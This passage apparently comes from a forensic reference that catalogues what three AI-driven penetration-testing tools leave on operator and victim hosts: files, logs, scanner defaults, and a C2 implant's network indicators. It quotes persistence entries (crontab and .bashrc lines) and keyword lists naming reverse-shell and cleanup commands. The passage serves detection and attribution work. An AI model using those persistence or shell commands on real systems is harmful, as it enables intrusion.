The tool keeps no store, so nothing moves one.

### Victim host

#### What reaches a target

The tool never talks to a target itself: `server.py` imports no HTTP client, and `client.py` uses
`requests` only to reach the operator's own server
([client.py:62](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/client.py#L62)).
Every packet a target sees comes from a program the server starts, so the target-side traces are
those programs' own defaults ([Scanners the agents drive](#scanners-the-agents-drive)). The source
fixes no User-Agent, header, probe path, payload file, callback service or account.

#### Command lines the server builds

| Tool call | Command and defaults | Source |
| --- | --- | --- |
| `nmap_scan` | `nmap -sV <target>` through the MCP client; `nmap -sCV -T4 -Pn <target>` on a direct API call without those keys | [server.py:170-194](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L170-L194), [client.py:161](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/client.py#L161) |
| `gobuster_scan`, `dirb_scan` | mode `dir`; wordlist `/usr/share/wordlists/dirb/common.txt` | [server.py:205-260](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L205-L260) |
| `nikto_scan` | `nikto -h <target>` | [server.py:271-288](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L271-L288) |
| `sqlmap_scan` | `sqlmap -u <url> --batch` | [server.py:299-320](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L299-L320) |
| `hydra_attack` | `hydra -t 4` | [server.py:405-420](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L405-L420) |
| `wpscan_analyze` | `wpscan --url <url>` | [server.py:483-486](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L483-L486) |
| `enum4linux_scan` | `enum4linux -a <target>` | [server.py:503](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L503), [server.py:511](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L511) |
| `john_crack` | `john --wordlist=/usr/share/wordlists/rockyou.txt` on a hash file on the Kali host; sends nothing to a target | [server.py:447-458](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L447-L458) |
| `metasploit_run` | `msfconsole -q -r /tmp/mks_msf_resource.rc`; module and option keys checked against fixed patterns, option values written as given | [server.py:345-364](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L345-L364) |
| `execute_command` | any string the model sends | [server.py:147-160](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L147-L160) |

The client always sends nmap's `additional_args`, so the server's `-T4 -Pn` default
([server.py:178](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L178))
never applies through it (read from the code, not run). `-sC` runs Nmap's default scripts, which
send HTTP requests with the scripting engine's User-Agent, and
`-sV` also runs Nmap's version-category scripts
([nmap.cc:2102-2103](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/nmap.cc#L2102-L2103),
[nse_main.lua:719-722](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/nse_main.lua#L719-L722)); at the default version intensity
of 7 ([NmapOps.cc:281](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/NmapOps.cc#L281)), one of them, `http-trane-info.nse`,
requests `/evox/about` from every HTTP port with the scripting engine's User-Agent
([http-trane-info.nse:67-78](https://github.com/nmap/nmap/blob/0ee561663c1d7d2d4e708cd414dccfd3d9df30d9/scripts/http-trane-info.nse#L67-L78)).
So that User-Agent does not tell `-sV` from `-sC` (inference).
Every route but `metasploit_run` and `execute_command` passes the model's `additional_args`, so
any flag, one that sets a User-Agent or a delay included, can be added. No delay or order is fixed,
and a scan ends at most 180 seconds after it began unless the model detaches it.

#### Files and callbacks on a target

None fixed. Reverse shells, uploads, web shells, accounts and callback services are all the model's
choice; a search of the repository for `interactsh`, `oast`, `collaborator`, `webhook`, `reverse`,
`shell.php`, `nc -` and `/dev/tcp` finds nothing.

### Attribution

Nothing a target sees names the tool: every trace is a scanner default, the same as a person
running the scanner by hand, and the same defaults as HexStrike AI's routes (`dirb/common.txt`,
`sqlmap --batch`, `hydra -t 4`). Signs of an agent without naming one: several different
scanners from one address inside one 180-second window. On the operator host, the stdout line
`Executing command: <command>`, the file `/tmp/mks_msf_resource.rc` (HexStrike's is
`/tmp/mcp_msf_resource.rc`), the `_mcp-kali` account and its units name the tool.

### Confidence

High: the source is two short files, read whole. Not determined: what a model adds through
`additional_args`; which MCP client is in use; the path of the private temp folder of
`kali-server-mcp.service`; where the journal is stored on a given host.

**No catalog line:** the tool keeps no store. Its only file is a temporary script it removes, and
its log goes to the standard streams. The Kali package's files are system paths outside every home.

## Villager

No public source repository was found. The evidence is the wheel of the
[PyPI release `villager` 0.2.1rc1](https://pypi.org/project/villager/0.2.1rc1/), the newest
release: `villager-0.2.1rc1-py3-none-any.whl`, 10,667,098 bytes, sha256
`c440177657b7c817c94b1d583e7e9bba1816bf56755313cf0903174651608790`, uploaded 2025-09-15. It was
downloaded on 2026-12-13 from the file address the
[PyPI JSON page](https://pypi.org/pypi/villager/json) lists for that release, whose size and sha256
match, and unpacked into an empty folder without importing or running anything. A citation
`<file> @<offset>` is a 0-based byte offset inside that file of the wheel, followed by the text
found there. The source archive of the same release and 18 older releases were not opened.

Villager is a Python task planner that turns a task into a graph of subtasks and sends each task's
prompt to a separate MCP service, which drives a Kali tool server and a browser. That service, the
Kali and browser servers, and the `config` module that names their addresses are not in the wheel.

### Operator host

#### Install marker and listener

- The wheel installs the entry point `villager = interfaces.boot:main`
  (`villager-0.2.1rc1.dist-info/entry_points.txt @18`) and the top-level package names `dist`,
  `interfaces`, `scheduler`, `test` and `tools` (`villager-0.2.1rc1.dist-info/top_level.txt @0`).
  The names are generic, so the `villager-0.2.1rc1.dist-info/` folder in the Python environment is
  the reliable marker of an install.
- `villager serve` listens on every interface:
  `interfaces/boot.py @165` `def serve(host: str = '0.0.0.0', port: int = 37695):`. A task starts
  with `interfaces/interface.py @3810` `@app.post("/task")`.

#### Files in the working directory

Every path is relative to the folder `villager serve` was started in. A search of every wheel file,
the `.pyc` and `.ipynb` files included, for `expanduser`, `Path.home`, `platformdirs`, `appdirs`,
`XDG_`, `APPDATA`, `/home/`, `/root/`, `$HOME` and `USERPROFILE` found nothing, and no file uses
`tempfile` or `/tmp`.

- `dataset_output/<uuid>.sharegpt.json`, one file per model call that returns structured task data
  (`scheduler/core/sharegpt_logger.py @377` `output_dir: str = "dataset_output"`;
  `@4177` `filename = f"{sharegpt_data['id']}.sharegpt.json"`). Each holds `id`, a `conversations`
  array of one `human` and one `gpt` message, `timestamp` and `metadata` (`@3819`, `@4023`). The
  timestamp is `datetime.now().isoformat()`, local time with no offset. The one call site is
  `scheduler/core/schemas/works/PydanticSafetyParser.py @2856` `log_sharegpt_conversation(`, so
  the folder holds the planner's structured calls, not the prompts sent to the MCP service.
- `dataset_output/backup/failed_<uuid>.json` for a failed write
  (`scheduler/core/sharegpt_logger.py @4845` `filename = f"failed_{uuid.uuid4()}.json"`).
- `<task id>.mermaid`, the task graph with one labelled line per task
  (`interfaces/interface.py @1467` `graph_name = f'./{task_id}.mermaid'`, written by
  `scheduler/core/tasks/task.py @2545` `self._trm.draw_graph(self.graph_name)`). The task id is
  `SERVER_UUID` from the missing `config` module (`interfaces/interface.py @427`
  `from config import SERVER_UUID`).
- Written only if outside code asks: `config.ini` (`tools/ini/iniworker.py @297`
  `with open("config.ini", "a") as f:`; nothing in the wheel imports that file) and
  `function_log.json` (`tools/logging.py @1956`
  `def __init__(self, filename="function_log.json"):`), whose logger defaults to the console
  (`@4964` `self._logging_stream: AbstractLoggingStream = LoggingToConsole()`).
- `console_agent.log`, rotated at 1 MB and kept 7 days, from a console test agent that runs only
  when its own file is run as a script, not from the `villager` command
  (`scheduler/core/console/agent_test.py @267`
  `loguru.logger.add("console_agent.log", rotation="1 MB", retention="7 days"`;
  `@5952` `if __name__ == '__main__':`).

Nothing in the wheel deletes these files, sets a retention period for them, or creates a service,
cron entry or startup item.

#### Processes and outbound traffic

- `scheduler/core/tools/common_tool.py` defines `os_execute_cmd`, which runs a string through a
  shell (`@236` `def os_execute_cmd(system_command: str):`, `@567` `shell=True`), and `pyeval`,
  which calls `eval()` on a string (`@63` `def pyeval`). If the planner reaches them, the command
  runs on the operator host, not a target; no call outside tests was found, so whether it does is
  not determined.
- Each task prompt goes to the MCP service with the settings of two servers
  (`scheduler/core/mcp_client/mcp_client.py @920`
  `'kali_driver': MCP['server']['kali_driver']`). Where they point is in the missing `config`.
- Two lookups of the operator's own public address exist with no caller in the wheel
  (`tools/get_current_ip/get_current.py @189` `requests.get('https://api.ipify.org',timeout=10)`;
  `tools/ip2locRough/ip2locRough.py @143` `url = f'http://ip-api.com/json/{ip}'`).

#### Relocation

| Method | Name | Moves | Replaces | Source |
| --- | --- | --- | --- | --- |
| Working directory | the folder `villager serve` starts in | `dataset_output/`, `<task id>.mermaid` and the files written only on request | none: no home-relative default | `scheduler/core/sharegpt_logger.py @377`, `interfaces/interface.py @1467` |
| Python argument | `ShareGPTLoggerConfig.output_dir` | the model-call record folder; nothing in the wheel sets it | `dataset_output` | `scheduler/core/sharegpt_logger.py @377` |
| Python argument | the file logger's `filename` | the function log, used only if a caller switches from the console | `function_log.json` | `tools/logging.py @1956` |
| Environment variable | `LOGGING_LEVEL` | filters console output only; not a store | `0` | `tools/logging.py @5278` `os.environ.get("LOGGING_LEVEL", 0)` |

### Victim host

#### What the wheel fixes for a target

Not determined. The wheel holds no code that sends a command or a request to a target: that is the
job of the missing MCP service and the Kali and browser servers behind it. A search of the `.py`,
`.json`, `.md` and `.txt` files under `interfaces`, `scheduler` and `tools` for `/tmp`,
`/var/www`, `webshell`, `reverse shell`, `wget`, `curl`, `authorized_keys`, `crontab`, `useradd`,
`bash -i`, `rm -rf` and `shred` found nothing, nor did one for `User-Agent`, `interactsh` and
`oast`. So the wheel fixes no command template, User-Agent, payload file, account or callback
service.

#### What the prompts steer

The planner prompt tells the model to use existing tools for security tasks, nuclei for
vulnerability scanning and msfconsole for system vulnerabilities
(`scheduler/core/tasks/task.py @12599` `如漏扫直接使用nuclei，系统漏洞直接使用msfconsole`, quoted as data). The
console test agent's prompt gives the model "the ability to operate Kali Linux Bash"
(`scheduler/core/console/agent_test.py @1625` `Kali Linux Bash`). Neither names a path on a target.
A nuclei run leaves nuclei's traces ([nuclei and interactsh](#nuclei-and-interactsh)); what
msfconsole does depends on the module the model picks.

#### Cleanup

None found: a search for `shred`, `HISTFILE`, `history -c`, `rm -rf`, `os.remove`, `unlink` and
`rmtree` found only an unrelated method of the task graph.

### Attribution

Nothing a target sees can be tied to Villager from the wheel. Its traffic is whatever the Kali and
browser servers send; do not read it as MCP-Kali-Server or HexStrike AI without evidence. On the
operator host, `villager-0.2.1rc1.dist-info/`, `dataset_output/*.sharegpt.json`, a `.mermaid` task
graph and a listener on TCP 37695 point to it.

### Confidence

Medium for the operator host: the wheel is the shipped code, but the `config` module and the
service it calls are missing, so the addresses and the task id are not determined. The victim side
is not determined. Also not determined: whether the planner reaches `os_execute_cmd`; whether the
bundled `RAGL.sqlite` knowledge base is read in a normal run; where `loguru` writes by default,
since its code is not in the wheel.

**No catalog line:** every file is relative to the working directory, and nothing is written under a
home.

## CyberStrikeAI

[Sycun/CyberStrikeAI](https://github.com/Sycun/CyberStrikeAI) at
[`af6cf7500c8eff357cc6c3f50e7c7b150fcfa836`](https://github.com/Sycun/CyberStrikeAI/commit/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836)
(2026-11-19). The original repository, `Ed1s0nZ/CyberStrikeAI`, was deleted by its author; this
commit is the original author's last one on the re-upload, and
[dylanwu-trender/CyberStrikeAI](https://github.com/dylanwu-trender/CyberStrikeAI), an independent
copy, serves the same commit with the same tree. Copies carry their own later commits and tags,
so a tag on a copy is not an original release.

CyberStrikeAI is a self-hosted AI penetration-testing platform: one Go server with a web console,
single-agent and multi-agent modes, more than a hundred wrapped security tools, a built-in
command-and-control (C2) server with its own implant, and a web shell manager. Its agent loop runs
in a Node.js worker built on the `pi` coding agent's library. It is the one tool in this sweep
that ships an implant, so it is the one with fixed files on a victim.

### Operator host

#### The install folder

All state sits under the folder the server runs in, which `run.sh` sets to the install folder, the
place the operator cloned the repository
([run.sh:6-7](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/run.sh#L6-L7)).
That folder has no fixed place, which is why there is no catalog line.

| Path in the install folder | What it holds | Source |
| --- | --- | --- |
| `config.yaml` (mode 0600), `config.yaml.backup` | settings, model API keys included; the backup is written before each save from the console | [config.go:1929](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/config/config.go#L1929), [handler/config.go:2075](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/handler/config.go#L2075) |
| `data/conversations.db` (with `-wal`, `-shm`) | the application database: conversations, messages, tool runs with arguments and output, approvals, C2 sessions and tasks, web shells, projects, users | [app.go:105-112](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/app/app.go#L105-L112), [database.go:29-34](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/database/database.go#L29-L34) |
| `data/knowledge.db` | the knowledge base and its retrieval log | [app.go:228-244](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/app/app.go#L228-L244) |
| `data/pi-sessions/<sha256 of conversation id>/<sha256 of agent id, NUL, session key>[-r<n>]/session.jsonl` | one session file per conversation and agent, in the format of [pi.md](pi.md#record-schema) | [pi_runner.go:270-299](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/multiagent/pi_runner.go#L270-L299) |
| `data/conversation_artifacts/<conversation id>/`, `data/workflow-checkpoints/<id>.ckpt` | summaries and oversized inputs; workflow checkpoints | [database.go:154](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/database/database.go#L154), [checkpoint_store.go:21](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/workflow/checkpoint_store.go#L21) |
| `data/tls/self-signed.pem` | the console's self-signed certificate and key | [main_server_tls.go:47](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/app/main_server_tls.go#L47) |
| `log/diagnostic-<YYYY-MM-DD>.log` | warnings and errors, one file per local day, kept 14 days | [daily_writer.go:44-48](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/logger/daily_writer.go#L44-L48), [daily_writer.go:67-87](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/logger/daily_writer.go#L67-L87) |
| `tmp/workspace/`, `tmp/reduction/` | the agent's download and analysis folder; full text of tool output cut short in the model's context | [app.go:386-389](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/app/app.go#L386-L389), [spill.go:63-69](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/tooloutput/spill.go#L63-L69) |
| `tmp/c2/` | C2 screenshots, uploads, downloads, and built implants under `tmp/c2/payloads` | [app.go:399-401](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/app/app.go#L399-L401) |
| `chat_uploads/<date>/<conversation id>/` | files attached in the chat | [chat_uploads.go:28](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/handler/chat_uploads.go#L28) |
| `skills/.pi/plantask/<conversation id>/<n>.json`, `agents/`, `roles/`, `tools/` | plan boards, and the agent, role and tool definitions the console can edit | [pi_plan_tools.go:41](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/multiagent/pi_plan_tools.go#L41), [app.go:427-433](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/app/app.go#L427-L433) |

A C2 task row records who made it: `source` is `ai` when the agent's tool created it
([c2_tools.go:316](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/app/c2_tools.go#L316))
and `manual` when the console did
([manager.go:452](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/manager.go#L452)).
Deleting a conversation removes its rows, session folders and working folders, but `tool_executions`
rows, with full arguments and output, have no foreign key and stay, by default for 90 days
([conversation.go:731-761](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/database/conversation.go#L731-L761),
[config.go:1286-1287](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/config/config.go#L1286-L1287)).

#### Outside the install folder

- The browser that used the console keeps the login under the local storage key `cyberstrike-auth`,
  with `token` and `expiresAt`
  ([auth.js:1](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/web/static/js/auth.js#L1)).
- `~/.cyberstrike/venvs/<name>/`, a Python virtual environment, made only when the model asks the
  script or package tool for an environment by a name other than `default`. With no name or
  `default` the tool uses `$VIRTUAL_ENV`, or else `venv/` in the project root, which is
  `CYBERSTRIKE_ROOT`, the git top level, or the current folder
  ([execute-python-script.yaml:12-41](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/execute-python-script.yaml#L12-L41),
  [install-python-package.yaml:12](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/install-python-package.yaml#L12)).
  It holds installed packages, not transcripts.
- In the system temp folder: `cyberstrike-pi-host-*` and, inside it, the worker's
  `cyberstrike-pi-*`, removed when a run ends and left by a killed server
  ([pi.go:113-119](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/agentruntime/pi.go#L113-L119));
  `cyberstrike-cgroup-<uid>-<hash>.lock` on Linux, not removed in the code read
  ([platform_linux.go:55](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/processguard/platform_linux.go#L55));
  and `dnslog_cookie.txt` from the callback tool below
  ([dnslog.yaml:5](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/dnslog.yaml#L5)).

#### Logs and processes

The main log goes to `log.output`. The `config.yaml` made on first start is a copy of
`config.example.yaml`, which sets `output: stdout`
([config.example.yaml:39](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/config.example.yaml#L39));
any other value is a file opened for append, and a file that can't be opened falls back to standard
output
([logger.go:35-47](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/logger/logger.go#L35-L47)).
The documentation's example systemd unit, not shipped as a file, sends it to the journal
([deployment.md:152](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/docs/zh-CN/deployment.md#L152)).
Wrapped tools start without a shell
([executor.go:187](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/security/executor.go#L187)),
with `TERM=xterm-256color`, `COLUMNS=256` and `LINES=40` added to their environment
([executor.go:188](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/security/executor.go#L188));
the generic `exec` tool runs `sh -c <model text>`
([exec.yaml:2-3](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/exec.yaml#L2-L3)).
FOFA lookups go out from the operator with `User-Agent: CyberStrikeAI/1.7.4`
([fofa.go:654](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/handler/fofa.go#L654)).
No Dockerfile or Compose file ships, so there are no named volumes.

#### Relocation

| Method | Name | Moves | Replaces | Source |
| --- | --- | --- | --- | --- |
| Command-line flag | `-config PATH` | the settings file, and the folder that config-relative keys resolve against | `config.yaml` in the working directory | [main.go:27](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/cmd/server/main.go#L27) |
| Config-file key | `database.path` | the conversation database, and the default Pi session root beside it | `data/conversations.db` | [config.go:1009](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/config/config.go#L1009), [agent_runtime.go:19-27](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/config/agent_runtime.go#L19-L27) |
| Config-file key | `database.knowledge_db_path` | the knowledge database | `data/knowledge.db` | [config.go:1010](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/config/config.go#L1010) |
| Config-file key | `agent_runtime.session_dir` | the Pi session folder | `data/pi-sessions` | [config.example.yaml:180](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/config.example.yaml#L180) |
| Config-file key | `agent.workspace_root_dir` | the per-conversation working folders | `tmp/workspace` | [config.go:1024-1025](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/config/config.go#L1024-L1025) |
| Config-file key | `multi_agent.runtime.reduction_root_dir` | spilled tool output | `tmp/reduction` | [config.go:173](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/config/config.go#L173) |
| Config-file key | `log.diagnostic_dir` | the diagnostic logs | `log` | [config.go:707](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/config/config.go#L707) |
| Config-file key | `log.output` | the main log | standard output | [config.example.yaml:39](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/config.example.yaml#L39) |
| Config-file keys | `skills_dir`, `tools_dir`, `roles_dir`, `agents_dir` | the definition folders | `skills`, `tools`, `roles`, `agents` | [config.go:50](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/config/config.go#L50), [app.go:432](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/app/app.go#L432) |
| Environment variable | `CYBERSTRIKE_ROOT` | the project root whose `venv/` the Python tools use | git top level, then the current folder | [execute-python-script.yaml:15-16](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/execute-python-script.yaml#L15-L16) |
| Generic base variable | `HOME` | the named virtual environments | the account's home | [execute-python-script.yaml:12](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/tools/execute-python-script.yaml#L12) |

`FOFA_API_KEY`, `ZOOMEYE_API_KEY`, `QUAKE_API_KEY` and `SHODAN_API_KEY` carry keys, not paths
([fofa.go:154-160](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/handler/fofa.go#L154-L160)).

### Victim host

#### The implant

The C2 server builds a Go implant (the beacon) from a template, stripped of symbols and build
paths ([payload_builder.go:197](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_builder.go#L197)).
Each default below is changeable in the listener settings or the build request
([types.go:123-142](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/types.go#L123-L142)).

| Item | Default | Source |
| --- | --- | --- |
| File name | `beacon_<goos>_<goarch>_<payload id>`, `.exe` on Windows, unless the builder is given a name | [payload_builder.go:182](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_builder.go#L182) |
| Paths | `POST /check_in`; `GET /tasks?session_id=<id>`; `/result`, `/upload`, `/file/` | [types.go:126-130](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/types.go#L126-L130), [types.go:151](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/types.go#L151), [beacon.go.tmpl:545](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_templates/beacon.go.tmpl#L545) |
| User-Agent | `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36` | [payload_builder.go:139](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_builder.go#L139) |
| Headers | `X-Implant-Token` and `X-Session-Token` on every request; the body is AES-256-GCM ciphertext, not JSON | [beacon.go.tmpl:518-520](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_templates/beacon.go.tmpl#L518-L520) |
| Sleep | 5 seconds, no jitter | [types.go:166](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/types.go#L166) |
| TCP transport | the first four bytes are `CSB1` | [beacon.go.tmpl:172](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_templates/beacon.go.tmpl#L172) |
| Rejected request | HTTP 404 with the body `<html><body><h1>404 Not Found</h1></body></html>` | [listener_http.go:461-465](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/listener_http.go#L461-L465) |

Commands run as `cmd /c <text>` on Windows and `/bin/sh -c <text>` elsewhere, so process records
show the implant as their parent
([beacon.go.tmpl:724](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_templates/beacon.go.tmpl#L724)).
Files the implant's tasks write:

| Path | Task | Removed | Source |
| --- | --- | --- | --- |
| `/tmp/.cs_ss.png` | screenshot on macOS (`screencapture -x`) or Linux (ImageMagick `import`); Windows uses a hidden PowerShell instead | by the same command line; left if the implant dies mid-task | [beacon.go.tmpl:991-995](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_templates/beacon.go.tmpl#L991-L995) |
| `<temp folder>/.cs_<unix nanoseconds>` (`.exe` on Windows), mode 0700 | load and run a binary the operator sent | after the child exits | [beacon.go.tmpl:1222-1230](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_templates/beacon.go.tmpl#L1222-L1230) |
| the implant itself | `self_delete` | two seconds after the task; persistence entries stay | [beacon.go.tmpl:1015](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_templates/beacon.go.tmpl#L1015) |

The `persist` task writes one of these, by a method named in the task or `auto`; the operator side
marks it as needing human approval
([types.go:114-122](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/types.go#L114-L122)):

| OS | Entry | Source |
| --- | --- | --- |
| Linux | `@reboot <implant path> &` added to the user's crontab | [beacon.go.tmpl:1275](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_templates/beacon.go.tmpl#L1275) |
| Linux | `(nohup <implant> &>/dev/null &) # cs` added to `~/.bashrc` | [beacon.go.tmpl:1282](https://github.com/Sycun/CyberStrikeAI/blob/af6cf7500c8eff357cc6c3f50e7c7b150fcfa836/internal/c2/payload_templates/beacon.go.tmpl#L1282) |
